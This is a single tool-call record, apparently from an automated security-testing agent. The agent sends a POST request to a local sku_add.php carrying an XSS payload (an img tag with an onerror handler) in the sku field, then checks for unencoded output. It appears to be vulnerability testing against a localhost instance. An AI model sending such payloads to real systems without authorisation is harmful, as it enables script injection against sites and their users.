# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test sku_add.php XSS with img payload in sku field, check 302 redirect and sku_system.php for unencoded script tags","directly_call_identifier":"test_sku_add_xss_img_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

